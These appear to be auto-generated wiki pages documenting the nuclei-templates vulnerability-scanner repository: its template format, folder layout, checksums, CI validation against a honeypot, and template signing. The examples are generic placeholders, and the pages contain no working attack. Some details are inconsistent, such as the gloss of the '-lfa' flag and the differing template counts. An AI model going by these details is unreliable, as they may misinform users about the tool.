- **info:** Main descriptive block with `name`, `author`, `severity`, `description`, `remediation`, and references.
- **classification:** Standard vulnerability metrics like CVSS, CWE, CVE IDs, and exploitability scores.
- **metadata:** Additional info such as `shodan-query`, `fofa-query`, framework, or vendor tags.
- **tags:** Comma-separated keywords to categorize the template across different axes.

Example snippet from a CVE template:

```yaml
id: CVE-2024-1380

info:
  name: Vulnerable Plugin XYZ - SQL Injection
  author: example_author
  severity: high
  description: Exploit details here.
  remediation: Upgrade to fixed version
  reference:
    - https://example.com/advisory

classification:
  cvss-score: 7.5
  cve-id: CVE-2024-1380
  cwe-id: CWE-89

metadata:
  shodan-query: "http.html:/vulnerable-plugin/"

tags: cve, sql-injection, wordpress, high
```

Sources: [http/cves/2024/CVE-2024-1380.yaml:1-40]()

### 2. Request Definition Section

Defines the protocol-specific interaction with the target. The most common is HTTP, but templates can also use cloud APIs, network protocols (TCP/UDP), DNS queries, file checks, SSL checks, JavaScript browser-based checks, or static code analysis.

**HTTP request example with raw payload:**

```yaml
http:
  - raw:
      - |
        POST /vulnerable-path HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        param1=value1&param2=value2
```

**Simple GET request example:**

```yaml
http:
  - method: GET
    path:
      - "{{BaseURL}}/login"
```

**Cloud request example:**

```yaml
cloud:
  - provider: aws
    service: s3
    operation: ListBuckets
```

Sources: [http/cves/2024/CVE-2024-1380.yaml:30-50](), [http/exposed-panels/gitea-login.yaml:27-30](), [cloud/aws/s3/s3-public-read.yaml:1-20]()

### 3. Matchers Section

Matchers specify conditions on the target’s response indicating vulnerability or detection. Supported matcher types permit fine-grained validation:

| Matcher Type | Description | Example |
|-|-|-|
| `word` | Matches specific words or phrases | `words: ["vulnerable"]` |
| `regex` | Regular expression matching | `regex: ["CVE-2024-\\d+"]` |
| `status` | Matches HTTP status codes | `status: [200, 302]` |
| `dsl` | Custom dynamic scripting language expressions | `dsl: ['status_code == 200', 'contains(body, "login")]` |
| `binary` | Binary content matching | Hex value matcher |
| `size` | Response size constraints | `size: 1024` |
| `xpath` | XML/HTML XPath expressions | Select nodes in HTML |

Matchers support logical conditions (`and`, `or`) to combine multiple criteria.

Sources: [http/cves/2023/CVE-2023-6063.yaml:50-72](), [http/vulnerabilities/ruijie/ruijie-rg-eg-web-mis-rce.yaml:20-35]()

### 4. Extractors Section

Extractors parse data fragments from responses for further use or reporting. Common extractor types:

- `regex`: Capture groups in response content.
- `dsl`: Extract using scripted conditions.
- `kval`: Extract key-value pairs from headers or JSON.

Example extractor:

```yaml
extractors:
  - type: regex
    name: csrf_token
    group: 1
    regex:
      - 'csrfMagicToken = \"(key:[a-f0-9]{40},\d+)'
```

Sources: [http/cves/2023/CVE-2023-26035.yaml:10-30]()

### 5. Flow Control

`flow` defines execution sequences for multi-request templates, enabling sophisticated checks.

```yaml
flow: http(1) && http(2)
```

or

```yaml
flow: |
  if (http(1)) {
      for (let i = 0; i < 2; i++) {
          http(2);
      }}
```

Sources: [http/cves/2023/CVE-2023-6063.yaml:30-45](), [http/cves/2023/CVE-2023-7028.yaml:35-50]()

### 6. Variables

Variables support dynamic payload generation and substitution:

```yaml
variables:
  randstr: '{{rand_text_alpha(8)}}'
```

Sources: [http/cves/2023/CVE-2023-0600.yaml:15-25]()

---

## Directory Hierarchy and Organization

The nuclei-templates repository organizes templates primarily by protocol type and detection purpose under major top-level directories:

```mermaid
graph TD
    ROOT["nuclei-templates/"]
    ROOT --> HTTP["http/ (9,205 templates)"]
    ROOT --> CLOUD["cloud/ (657 templates)"]
    ROOT --> NETWORK["network/ (257 templates)"]
    ROOT --> FILE["file/ (436 templates)"]
    ROOT --> CODE["code/ (250 templates)"]
    ROOT --> JAVASCRIPT["javascript/"]
    ROOT --> DNS["dns/"]
    ROOT --> SSL["ssl/"]
    ROOT --> HEADLESS["headless/"]
    ROOT --> HELPERS["helpers/"]

    HTTP --> HTTP_CVES["cves/"]
    HTTP --> HTTP_VULN["vulnerabilities/"]
    HTTP --> HTTP_TECH["technologies/"]
    HTTP --> HTTP_PANELS["exposed-panels/"]
    HTTP --> HTTP_MISCONFIG["misconfiguration/"]
    HTTP --> HTTP_EXPOSURES["exposures/"]
    HTTP --> HTTP_TOKEN["token-spray/"]

    CLOUD --> CLOUD_AWS["aws/"]
    CLOUD --> CLOUD_AZURE["azure/"]
    CLOUD --> CLOUD_GCP["gcp/"]
    CLOUD --> CLOUD_ALIBABA["alibaba/"]
    CLOUD --> CLOUD_ENUM["enum/"]

    HELPERS --> HELPERS_WORDLISTS["wordlists/"]
    HELPERS_WORDLISTS --> WP_PLUGINS["wordpress-plugins.txt"]
    HELPERS_WORDLISTS --> WP_THEMES["wordpress-themes.txt"]
    HELPERS --> HELPERS_WP_PLUGINS["wordpress/plugins/"]
```

### Description of Top-Level Folders

| Directory       | Description                                              | Approximate Template Count   |
|-----------------|----------------------------------------------------------|-----------------------------|
| `http/`         | HTTP/HTTPS templates, including CVE, technologies, panels, misconfigs | 9,205                       |
| `cloud/`        | Cloud provider API security templates (AWS, Azure, GCP) | 657                         |
| `network/`      | Network protocol checks (TCP, UDP)                       | 257                         |
| `file/`         | File content and existence checks                         | 436                         |
| `code/`         | Static code analysis, source code checks                  | 250                         |
| `javascript/`   | JS-based detection and vulnerability checks              | N/A                         |
| `dns/`          | DNS-based checks such as zone transfer                    | N/A                         |
| `ssl/`          | SSL/TLS certificate and protocol checks                   | N/A                         |
| `headless/`     | Headless browser check templates                          | N/A                         |
| `helpers/`      | Supporting data files (wordlists, plugin versions)        | N/A                         |

Sources: [templates-checksum.txt:1-80](), [.new-additions:1-70]()

---

## Template Categorization by Tags, Severity, Type, and Protocol

### Categorization Dimensions

Templates are classified along multiple dimensions:

- **Type (Purpose):** CVE-based, technology detection, misconfiguration, exposure, API token spray, etc.
- **Severity:** critical, high, medium, low, info, unknown
- **Tags:** Multi-purpose searchable keywords such as `cve`, `wordpress`, `xss`, `panel`, `misconfig`
- **Protocol:** HTTP, cloud, network, dns, ssl, file, code, javascript

---

### Template Categorization Diagram

```mermaid
graph TD
    TemplateClassification["Template Classification"]

    TemplateClassification --> Type["Type (Purpose)"]
    TemplateClassification --> Severity["Severity Level"]
    TemplateClassification --> Tags["Tags"]
    TemplateClassification --> Protocol["Protocol"]

    Type --> CVE["CVE Templates"]
    Type --> TechDetect["Technology Detection"]
    Type --> Misconfig["Misconfiguration"]
    Type --> Exposure["Exposure/Disclosure"]
    Type --> Panel["Exposed Panels"]

    Severity --> Critical["critical"]
    Severity --> High["high"]
    Severity --> Medium["medium"]
    Severity --> Low["low"]
    Severity --> Info["info"]

    Tags --> CVETags["cve, cve2024, vulnerable"]
    Tags --> TechTags["wordpress, wp-plugin, tech, fingerprint"]
    Tags --> MiscTags["misconfig, exposure"]
    Tags --> PanelTags["panel, login, detect"]

    Protocol --> HTTPProto["http"]
    Protocol --> CloudProto["cloud"]
    Protocol --> NetworkProto["network"]
    Protocol --> FileProto["file"]
    Protocol --> CodeProto["code"]
    Protocol --> JSProto["javascript"]
    Protocol --> DNSProto["dns"]
    Protocol --> SSLProto["ssl"]
```

### Tag and Severity Statistics (Excerpt from TEMPLATES-STATS.md)

| Tag          | Count | Severity    | Count | Type       | Count  | Directory | Count    |
|--------------|-------|-------------|-------|------------|--------|-----------|----------|
| vuln         | 6621  | info        | 4997  | file       | 447    | http      | 10890    |
| cve          | 4221  | high        | 2893  | dns        | 33     | cloud     | 663      |
| discovery    | 3717  | medium      | 2789  | network    | 281    | file      | 436      |
| wordpress    | 1643  | critical    | 1788  | dast       | 249    | code      | 286      |
| panel        | 1523  | low         | 504   | workflows  | 206    | network   | 281      |

Sources: [TEMPLATES-STATS.md:1-20](), [TOP-10.md:1-15]()

---

## Naming Conventions and Template Placement

### File Naming Patterns by Template Type

| Template Type         | File Path Pattern                     | Example Filename                |
|-----------------------|-------------------------------------|--------------------------------|
| CVE Templates         | `http/cves/YYYY/CVE-YYYY-XXXXX.yaml` | `CVE-2024-1380.yaml`            |
| Exposed Panels        | `http/exposed-panels/*-panel.yaml`   | `gitea-login-panel.yaml`        |
| Technology Detection  | `http/technologies/*-detect.yaml`    | `gitea-detect.yaml`             |
| Misconfiguration      | `http/misconfiguration/*.yaml`       | `https-to-http-redirect.yaml`   |
| WordPress Plugins     | `http/technologies/wordpress/plugins/*.yaml` | `burst-statistics.yaml`       |

### Template IDs

The `id` field within templates matches the filename without `.yaml`:
```yaml
# File: http/cves/2024/CVE-2024-1380.yaml
id: CVE-2024-1380

# File: http/exposed-panels/gitea-login.yaml
id: gitea-login

# File: http/technologies/gitea-detect.yaml
id: gitea-detect
```

Sources: [http/cves/2024/CVE-2024-1380.yaml:1-5](), [http/exposed-panels/gitea-login.yaml:1-5](), [http/technologies/gitea-detect.yaml:1-5]()

---

## Helper Files and Their Role in Template Organization

Helper files aid templates by providing wordlists and version data essential for accurate detection.

### WordLists

- `helpers/wordlists/wordpress-plugins.txt` — 8,000+ plugin slugs used by WordPress vulnerability and detection templates.
- `helpers/wordlists/wordpress-themes.txt` — 4,000+ WordPress theme names.

### Plugin Version Tracking

Templates under `http/technologies/wordpress/plugins/` utilize individual version tracking files from `helpers/wordpress/plugins/` for update checks.

```
helpers/
├── wordlists/
│   ├── wordpress-plugins.txt
│   ├── wordpress-themes.txt
│   └── ...
└── wordpress/
    └── plugins/
        ├── advanced-custom-fields.txt
        ├── burst-statistics.txt
        └── ...
```

Sources: [helpers/wordlists/wordpress-plugins.txt:1-50](), [http/technologies/wordpress/plugins/burst-statistics.yaml:19-22]()

---

## Summary

The nuclei-templates repository enforces a consistent and extensible YAML-based template format organized according to protocol and detection type. Templates are categorized by tags, severity, and type for efficient querying and management.

Understanding the layered YAML structure, directory placement conventions, and categorization methods enables contributors and maintainers to work effectively within the nuclei-templates ecosystem.

---

# Appendix: Bridging Natural Language to Code Entities

## 1. Template Structure to Code Entity Space

```mermaid
graph TD
    NL["Natural Language: Template Structure"]
    CE["Code Entities: Template Fields and Sections"]

    NL --> ID["id"]
    NL --> INFO["info block"]
    NL --> CLASS["classification"]
    NL --> META["metadata"]
    NL --> TAGS["tags"]
    NL --> REQ["request definitions"]
    NL --> MATCH["matchers"]
    NL --> EXTR["extractors"]
    NL --> FLOW["flow"]
    NL --> VARS["variables"]

    ID --- CE_ID["id (string) -- http/cves/2024/CVE-2024-1380.yaml:1-3"]
    INFO --- CE_INFO["info struct (name, severity, author) -- http/cves/2024/CVE-2024-1380.yaml:4-28"]
    CLASS --- CE_CLASS["classification struct -- http/cves/2024/CVE-2024-1380.yaml:18-27"]
    META --- CE_META["metadata struct -- http/cves/2024/CVE-2024-1380.yaml:28-35"]
    TAGS --- CE_TAGS["tags field -- http/cves/2024/CVE-2024-1380.yaml:37"]
    REQ --- CE_HTTP["http field (requests) -- http/cves/2024/CVE-2024-1380.yaml:38-91"]
    MATCH --- CE_MATCH["matchers list -- http/cves/2024/CVE-2024-1380.yaml:70-90"]
    EXTR --- CE_EXTR["extractors list -- http/cves/2024/CVE-2024-1380.yaml:90-100"]
    FLOW --- CE_FLOW["flow directive -- http/cves/2023/CVE-2023-6063.yaml:30-45"]
    VARS --- CE_VARS["variables map -- http/cves/2023/CVE-2023-0600.yaml:10-25"]
```

## 2. Protocol Directories to Template Types and Code Examples

```mermaid
graph TD
    DIRS["Directories / Protocol Domains"]
    TEMPLATES["Template Types"]
    CODE["Example Files"]

    DIRS --> HTTPDIR["http/"]
    DIRS --> CLOUDEED["cloud/"]
    DIRS --> NETWORKDIR["network/"]
    DIRS --> FILEDIR["file/"]
    DIRS --> CODEDIR["code/"]
    DIRS --> JS["javascript/"]

    HTTPDIR --> CVESUB["http/cves/"]
    HTTPDIR --> PANELSUB["http/exposed-panels/"]
    HTTPDIR --> MISCONFIGSUB["http/misconfiguration/"]
    HTTPDIR --> TECHS["http/technologies/"]

    CVESUB --> CVEFILE["Example: CVE-2024-1380.yaml"]
    PANELSUB --> PANELFILE["Example: gitea-login.yaml"]
    MISCONFIGSUB --> MISCONFIGFILE["Example: https-to-http-redirect.yaml"]
    TECHS --> TECHFILE["Example: wordpress-burst-statistics.yaml"]

    CLOUDEED --> AWS["cloud/aws/"]
    CLOUDEED --> AZURE["cloud/azure/"]
    CLOUDEED --> GCP["cloud/gcp/"]

    AWS --> AWSFILE["Example: s3-public-read.yaml"]

    NETWORKDIR --> NETVULN["network/detection/"]
    NETVULN --> NETFILE["Example: unauth-java-message-broker-detect.yaml"]

    FILEDIR --> FILEVULN["file/logs/"]
    FILEVULN --> FILELOG["Example: nodejs-framework-exceptions.yaml"]

    CODEDIR --> CODEANAL["code/"]
    JS --> JSDETECT["javascript/enumeration/"]
```

Sources: [.new-additions:1-80](), [http/cves/2024/CVE-2024-1380.yaml:1-100](), [http/exposed-panels/gitea-login.yaml:1-40](), [http/technologies/wordpress/plugins/burst-statistics.yaml:1-20]()

---

This completes the comprehensive overview of the Template Structure and Organization for nuclei-templates. For further details on validation, checksums, or exclusions, see the respective child wiki pages.

---

# Page: Template Checksums and Validation

# Template Checksums and Validation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/wordpress-plugins-update-requirements.txt](.github/scripts/wordpress-plugins-update-requirements.txt)
- [.github/scripts/wordpress-plugins-update.py](.github/scripts/wordpress-plugins-update.py)
- [.github/workflows/autoassign.yml](.github/workflows/autoassign.yml)
- [.github/workflows/cve2json.yml](.github/workflows/cve2json.yml)
- [.github/workflows/new-templates.yml](.github/workflows/new-templates.yml)
- [.github/workflows/readme-update.yml](.github/workflows/readme-update.yml)
- [.github/workflows/template-checksum.yml](.github/workflows/template-checksum.yml)
- [.github/workflows/template-sign.yml](.github/workflows/template-sign.yml)
- [.github/workflows/templateman.yml](.github/workflows/templateman.yml)
- [.github/workflows/templates-stats.yml](.github/workflows/templates-stats.yml)
- [.github/workflows/tests.yml](.github/workflows/tests.yml)
- [.github/workflows/wordpress-plugins-update.yml](.github/workflows/wordpress-plugins-update.yml)
- [.new-additions](.new-additions)
- [cves.json](cves.json)
- [cves.json-checksum.txt](cves.json-checksum.txt)
- [helpers/wordlists/wordpress-plugins.txt](helpers/wordlists/wordpress-plugins.txt)
- [helpers/wordlists/wordpress-themes.txt](helpers/wordlists/wordpress-themes.txt)
- [http/cves/2020/CVE-2020-13700.yaml](http/cves/2020/CVE-2020-13700.yaml)
- [http/cves/2023/CVE-2023-38992.yaml](http/cves/2023/CVE-2023-38992.yaml)
- [http/cves/2024/CVE-2024-23167.yaml](http/cves/2024/CVE-2024-23167.yaml)
- [http/cves/2024/CVE-2024-41667.yaml](http/cves/2024/CVE-2024-41667.yaml)
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml](http/technologies/wordpress/plugins/advanced-custom-fields.yaml)
- [http/technologies/wordpress/plugins/burst-statistics.yaml](http/technologies/wordpress/plugins/burst-statistics.yaml)
- [http/vulnerabilities/other/fumengyun-sqli.yaml](http/vulnerabilities/other/fumengyun-sqli.yaml)
- [javascript/enumeration/minecraft-enum.yaml](javascript/enumeration/minecraft-enum.yaml)
- [network/detection/esmtp-detect.yaml](network/detection/esmtp-detect.yaml)
- [network/detection/exim-detect.yaml](network/detection/exim-detect.yaml)
- [network/detection/imap-detect.yaml](network/detection/imap-detect.yaml)
- [network/detection/totemomail-smtp-detect.yaml](network/detection/totemomail-smtp-detect.yaml)
- [templates-checksum.txt](templates-checksum.txt)

</details>



This document describes the integrity verification and quality assurance systems that ensure templates in the nuclei-templates repository remain valid, secure, and properly signed. This includes the checksum generation system, the three-stage validation pipeline, and the cryptographic signing process.

For information about template structure and organization, see [Template Structure and Organization](#2.1). For information about template exclusion mechanisms, see [Template Exclusion Rules](#2.3).

## Checksum System

The checksum system provides integrity verification for all templates in the repository through cryptographic hashing. Each template file is tracked with a SHA-1 hash in `templates-checksum.txt`, enabling detection of unauthorized modifications and ensuring template authenticity.

### Checksum File Format

The `templates-checksum.txt` file contains one entry per file, following this structure:

```
filepath:sha1hash
```

Example entries from [templates-checksum.txt:1-10]():

```
CODE_OF_CONDUCT.md:5c581b341cecd31ea4a275098ec84be9951f1593
CONTRIBUTING.md:46e3b2587d9c787915e5cb7e85b7469772956a87
LICENSE.md:e8be6d192a31325529d5762e0712aa76501a01d0
PULL_REQUEST_TEMPLATE.md:489603a191042380e8a994b938590609cbe7d3df
README.md:21172616713f4f18a444f92462c527753365b027
```

The file tracks all YAML templates, documentation files, and helper resources, totaling over 11,000+ entries.

### Checksum Generation Workflow

#### Template Checksum Workflow Structure

```mermaid
graph TB
    TRIGGER["Push to main branch<br/>(*.yaml files changed)"]
    CHECKOUT["actions/checkout@v5"]
    GENERATE["projectdiscovery/actions/generate/checksum@v1"]
    CHECKSUM_FILE["templates-checksum.txt"]
    GIT_STATUS["git status"]
    GIT_SETUP["projectdiscovery/actions/setup/git@v1"]
    COMMIT["projectdiscovery/actions/commit@v1"]
    PULL["git pull --rebase"]
    PUSH["git push"]
    
    TRIGGER --> CHECKOUT
    CHECKOUT --> GENERATE
    GENERATE -->|generates| CHECKSUM_FILE
    CHECKSUM_FILE --> GIT_STATUS
    GIT_STATUS --> GIT_SETUP
    GIT_SETUP --> COMMIT
    COMMIT -->|"message: 'chore: generate templates checksum 🤖'"| PULL
    PULL --> PUSH
    
    class CHECKSUM_FILE fill:#f9f9f9
```

The workflow is defined in [.github/workflows/template-checksum.yml:1-34](). It executes automatically when:
- Any `.yaml` file is pushed to the `main` branch ([.github/workflows/template-checksum.yml:5-8]())
- Manual trigger via `workflow_dispatch` ([.github/workflows/template-checksum.yml:9]())

Key workflow parameters:
- **Checksum file path**: Configured as environment variable `CHECKSUM_FILE: 'templates-checksum.txt'` ([.github/workflows/template-checksum.yml:12]())
- **Templates directory**: `${{ github.workspace }}` ([.github/workflows/template-checksum.yml:22]())
- **Action**: `projectdiscovery/actions/generate/checksum@v1` ([.github/workflows/template-checksum.yml:20]())

**Sources**: [.github/workflows/template-checksum.yml](), [templates-checksum.txt]()

### Purpose and Integration

The checksum system serves multiple purposes:

| Purpose | Implementation |
|---------|----------------|
| **Integrity Verification** | Nuclei engine validates checksums before executing templates |
| **Change Detection** | CI/CD identifies modified templates automatically |
| **Tamper Prevention** | Unauthorized modifications are immediately detectable |
| **Version Control** | Git tracks checksum changes, creating audit trail |
| **Distribution Validation** | Users can verify downloaded templates match official versions |

The checksum file integrates with the template signing system to provide cryptographic guarantees of template authenticity and integrity.

**Sources**: [.github/workflows/template-checksum.yml](), [templates-checksum.txt]()

## Template Validation Pipeline

All templates undergo a three-stage validation pipeline before merging into the main branch. This ensures syntactic correctness, logical validity, and minimal false-positive rates.

### Validation Pipeline Architecture

```mermaid
graph LR
    PR["Pull Request<br/>(*.yaml changes)"]
    
    subgraph "Stage 1: YAML Lint"
        LINT_ACTION["karancode/yamllint-github-action@v2.1.1"]
        LINT_CONFIG[".yamllint config"]
        LINT_COMMENT["Post lint comments"]
    end
    
    subgraph "Stage 2: Nuclei Validate"
        NUCLEI_SETUP["projectdiscovery/nuclei-action@v3"]
        NUCLEI_CMD["nuclei -duc -validate -lfa"]
        NUCLEI_FLAGS["Flags:<br/>-ud workspace<br/>-w workflows/<br/>-et .github/<br/>-ept code<br/>-et helpers/payloads/"]
    end
    
    subgraph "Stage 3: Weak Matcher Check"
        PATH_FILTER["dorny/paths-filter@v4"]
        HONEYPOT["honey.scanme.sh"]
        WEAK_SCRIPT["weak-matcher-checks.sh"]
        LABEL["Add 'false-positive' label"]
    end
    
    PR --> LINT_ACTION
    LINT_ACTION --> LINT_CONFIG
    LINT_CONFIG --> LINT_COMMENT
    LINT_COMMENT --> NUCLEI_SETUP
    NUCLEI_SETUP --> NUCLEI_CMD
    NUCLEI_CMD --> NUCLEI_FLAGS
    NUCLEI_FLAGS --> PATH_FILTER
    PATH_FILTER --> WEAK_SCRIPT
    WEAK_SCRIPT --> HONEYPOT
    HONEYPOT --> LABEL
    
    class HONEYPOT fill:#f9f9f9
```

**Sources**: [.github/workflows/tests.yml]()

### Stage 1: YAML Linting

The first validation stage checks YAML syntax and style conformance using `yamllint`.

**Workflow Configuration** ([.github/workflows/tests.yml:10-19]()):
- **Action**: `karancode/yamllint-github-action@v2.1.1`
- **Config file**: `.yamllint` (repository root)
- **Strict mode**: `false` (allows warnings)
- **Comment posting**: `true` (adds inline PR comments)

The linter validates:
- YAML syntax correctness
- Indentation consistency
- Line length limits
- Key duplication
- Document structure

**Sources**: [.github/workflows/tests.yml:10-19]()

### Stage 2: Nuclei Validation

The second stage validates template logic using the Nuclei engine's built-in validator.

**Validation Command** ([.github/workflows/tests.yml:31]()):
```bash
nuclei -duc -validate -lfa -ud $GITHUB_WORKSPACE -w workflows/ -et .github/ -ept code -et helpers/payloads/
```

**Flag Breakdown**:

| Flag | Purpose |
|------|---------|
| `-duc` | Disable update check |
| `-validate` | Enable validation mode |
| `-lfa` | List all findings |
| `-ud $GITHUB_WORKSPACE` | Set templates directory |
| `-w workflows/` | Include workflows directory |
| `-et .github/` | Exclude `.github/` directory |
| `-ept code` | Exclude path type `code` |
| `-et helpers/payloads/` | Exclude `helpers/payloads/` |

The validator checks:
- Template metadata completeness
- Matcher/extractor syntax
- DSL expression validity
- HTTP request structure
- Variable references
- Workflow logic

**Sources**: [.github/workflows/tests.yml:21-31]()

### Stage 3: Weak Matcher Testing

The third stage tests templates against a honeypot server to detect weak matchers that produce false positives.

#### Weak Matcher Check Flow

```mermaid
graph TB
    FILTER_CHANGED["dorny/paths-filter@v4<br/>Detect changed templates"]
    CHANGED_FILES["CHANGED_FILES env variable"]
    HONEYPOT_URL["HONEYPOT_URL: 'http://honey.scanme.sh'"]
    SCRIPT["bash weak-matcher-checks.sh"]
    NUCLEI_RUN["nuclei -u honey.scanme.sh<br/>-t changed_templates"]
    
    CHECK_RESULTS{Results?}
    SET_WEAK["Set weak=true output"]
    COMMENT["Post PR comment with findings"]
    ADD_LABEL["Add 'false-positive' label"]
    
    FILTER_CHANGED --> CHANGED_FILES
    CHANGED_FILES --> HONEYPOT_URL
    HONEYPOT_URL --> SCRIPT
    SCRIPT --> NUCLEI_RUN
    NUCLEI_RUN --> CHECK_RESULTS
    CHECK_RESULTS -->|"Matches found"| SET_WEAK
    SET_WEAK --> COMMENT
    COMMENT --> ADD_LABEL
    CHECK_RESULTS -->|"No matches"| PASS["Pass validation"]
    
    class HONEYPOT_URL fill:#f9f9f9
```

**Configuration** ([.github/workflows/tests.yml:33-83]()):
- **Honeypot**: `http://honey.scanme.sh` ([.github/workflows/tests.yml:41]())
- **Script**: `.github/scripts/weak-matcher-checks.sh` ([.github/workflows/tests.yml:58]())
- **Path filter**: Detects added/modified `.yml` and `.yaml` files ([.github/workflows/tests.yml:44-54]())

**Process**:
1. Filter identifies changed templates using `dorny/paths-filter@v4`
2. Script executes `nuclei` against honeypot with changed templates
3. Any matches indicate overly broad matchers
4. Workflow posts comment with findings and adds `false-positive` label

This prevents templates with matchers that match generic responses (e.g., matching any 200 OK response).

**Sources**: [.github/workflows/tests.yml:33-83]()

### Validation Dependencies

The validation stages run in sequence with dependencies:

```mermaid
graph LR
    LINT["Stage 1: Lint"]
    VALIDATE["Stage 2: Validate<br/>(needs: lint)"]
    WEAK["Stage 3: Weak Matcher<br/>(needs: lint)"]
    
    LINT --> VALIDATE
    LINT --> WEAK
```

Both Stage 2 and Stage 3 depend on Stage 1 completion ([.github/workflows/tests.yml:22]() and [.github/workflows/tests.yml:34]()), but run in parallel with each other.

**Sources**: [.github/workflows/tests.yml]()

## Template Signing Process

Templates are cryptographically signed using the Nuclei signing mechanism to ensure authenticity and prevent tampering. The signing process occurs in two phases: Linux signing for all templates, followed by Windows-specific re-signing.

### Two-Phase Signing Architecture

```mermaid
graph TB
    TRIGGER["Push to main<br/>(*.yaml files)"]
    
    subgraph "Phase 1: Linux Signing"
        L_CHECKOUT["actions/checkout@v5"]
        L_NUCLEI["projectdiscovery/nuclei-action@v3"]
        L_SIGN_CMD["nuclei -lfa -duc -sign -ud workspace -t ."]
        L_CERT["NUCLEI_USER_CERTIFICATE<br/>(from secrets)"]
        L_KEY["NUCLEI_USER_PRIVATE_KEY<br/>(from secrets)"]
        L_COMMIT["Commit signed templates"]
        L_PUSH["Push to main"]
    end
    
    subgraph "Phase 2: Windows Re-signing"
        W_CHECKOUT["actions/checkout@v5"]
        W_NUCLEI_INSTALL["projectdiscovery/nuclei-action@v3"]
        W_SIGN_CMD["nuclei -lfa -duc -sign<br/>-ud workspace<br/>-t code/windows/audit"]
        W_CERT["NUCLEI_USER_CERTIFICATE"]
        W_KEY["NUCLEI_USER_PRIVATE_KEY"]
        W_COMMIT["Commit Windows templates"]
        W_PUSH["Push to main"]
    end
    
    TRIGGER --> L_CHECKOUT
    L_CHECKOUT --> L_NUCLEI
    L_NUCLEI --> L_SIGN_CMD
    L_SIGN_CMD --> L_CERT
    L_SIGN_CMD --> L_KEY
    L_CERT --> L_COMMIT
    L_KEY --> L_COMMIT
    L_COMMIT --> L_PUSH
    L_PUSH --> W_CHECKOUT
    
    W_CHECKOUT --> W_NUCLEI_INSTALL
    W_NUCLEI_INSTALL --> W_SIGN_CMD
    W_SIGN_CMD --> W_CERT
    W_SIGN_CMD --> W_KEY
    W_CERT --> W_COMMIT
    W_KEY --> W_COMMIT
    W_COMMIT --> W_PUSH
    
    class L_CERT fill:#f9f9f9
    class L_KEY fill:#f9f9f9
    class W_CERT fill:#f9f9f9
    class W_KEY fill:#f9f9f9
```

**Sources**: [.github/workflows/template-sign.yml]()

### Phase 1: Linux Template Signing

The primary signing phase signs all templates using Linux-based infrastructure.

**Workflow Definition** ([.github/workflows/template-sign.yml:12-33]()):

```yaml
name: Sign All Templates (Linux)
runs-on: ubuntu-latest
```

**Signing Command** ([.github/workflows/template-sign.yml:21]()):
```bash
nuclei -lfa -duc -sign -ud $GITHUB_WORKSPACE -t .
```

**Flag Breakdown**:

| Flag | Purpose |
|------|---------|
| `-lfa` | List all findings |
| `-duc` | Disable update check |
| `-sign` | Enable signing mode |
| `-ud $GITHUB_WORKSPACE` | Templates directory |
| `-t .` | Sign all templates in directory |

**Certificate Management**:
- Certificate: `${{ secrets.NUCLEI_USER_CERTIFICATE }}` ([.github/workflows/template-sign.yml:23]())
- Private Key: `${{ secrets.NUCLEI_USER_PRIVATE_KEY }}` ([.github/workflows/template-sign.yml:24]())

These secrets are configured at the repository level and accessed via GitHub Actions secrets.

**Sources**: [.github/workflows/template-sign.yml:12-33]()

### Phase 2: Windows Template Re-signing

Windows-specific templates in `code/windows/audit` require re-signing using Windows infrastructure due to platform-specific signing requirements.

**Workflow Configuration** ([.github/workflows/template-sign.yml:35-78]()):

```yaml
name: Sign Windows Templates
needs: linux-sign
runs-on: windows-latest
```

**Key Differences from Linux Signing**:

| Aspect | Windows Process |
|--------|-----------------|
| **Dependency** | Requires `linux-sign` job completion ([.github/workflows/template-sign.yml:37]()) |
| **Nuclei Installation** | `projectdiscovery/nuclei-action@v3` ([.github/workflows/template-sign.yml:43-45]()) |
| **Target Path** | Only `code/windows/audit` ([.github/workflows/template-sign.yml:49]()) |
| **Shell** | Bash on Windows ([.github/workflows/template-sign.yml:49,52,56,65,71,77]()) |

**Signing Command** ([.github/workflows/template-sign.yml:49]()):
```bash
nuclei -lfa -duc -sign -ud "${{ github.workspace }}" -t "code/windows/audit"
```

The Windows re-signing uses the same certificate and private key as Linux signing ([.github/workflows/template-sign.yml:51-52]()).

**Sources**: [.github/workflows/template-sign.yml:35-78]()

### Signature Format and Storage

Template signatures are embedded directly in the YAML files as `# digest:` comments at the end of each template.

**Example Signature** ([http/technologies/wordpress/plugins/burst-statistics.yaml:49]()):
```yaml
# digest: 4a0a00473045022100dd82885348b21d7574e928d8c2021bd3bad4fb200b4739f24ab34b392a9934f0022071306d363ade956877fd7745f055f10a9ccee067e5e6d21283815168729a00f3:922c64590222798bb761d5b6d8e72950
```

**Signature Components**:

| Component | Description |
|-----------|-------------|
| `4a0a0047...` | Cryptographic signature (ECDSA or similar) |
| `:922c645...` | Hash of the template content |

The Nuclei engine validates these signatures before executing templates, ensuring they haven't been modified since signing.

**Sources**: [http/technologies/wordpress/plugins/burst-statistics.yaml:49](), [http/technologies/wordpress/plugins/advanced-custom-fields.yaml:49]()

### Commit Strategy

Both signing phases use automated commits with rebase-and-push strategy to handle concurrent modifications.

**Linux Phase** ([.github/workflows/template-sign.yml:30-33]()):
```bash
git pull origin $GITHUB_REF --rebase
git push origin $GITHUB_REF
```

**Windows Phase** ([.github/workflows/template-sign.yml:74-77]()):
```bash
git remote update
git pull origin ${{ github.ref }} --rebase || exit 1
git push origin ${{ github.ref }} || (git remote update && git pull origin ${{ github.ref }} --rebase && git push origin ${{ github.ref }})
```

The Windows phase includes additional retry logic to handle race conditions between the two phases.

**Sources**: [.github/workflows/template-sign.yml:30-33,74-77]()

## New Additions Tracking

The `.new-additions` file tracks templates added since the last release tag, enabling users to identify and test newly contributed templates.

### New Additions Workflow

```mermaid
graph TB
    TRIGGER_PUSH["Push to main<br/>(*.yaml files)"]
    TRIGGER_RELEASE["Release published"]
    CHECKOUT["actions/checkout@v5<br/>(fetch-depth: 0)"]
    GET_TAG["LATEST_TAG = git describe --tags<br/>git rev-list --tags --max-count=1"]
    DIFF["git diff --name-only<br/>--diff-filter=A<br/>LATEST_TAG @ ."]
    FILTER["grep -v '^.github/'<br/>grep '\.yaml$'"]
    OUTPUT[".new-additions file"]
    COMMIT["Commit with message:<br/>'chore: generate new addition list 🤖'"]
    PUSH["git push"]
    
    TRIGGER_PUSH --> CHECKOUT
    TRIGGER_RELEASE --> CHECKOUT
    CHECKOUT --> GET_TAG
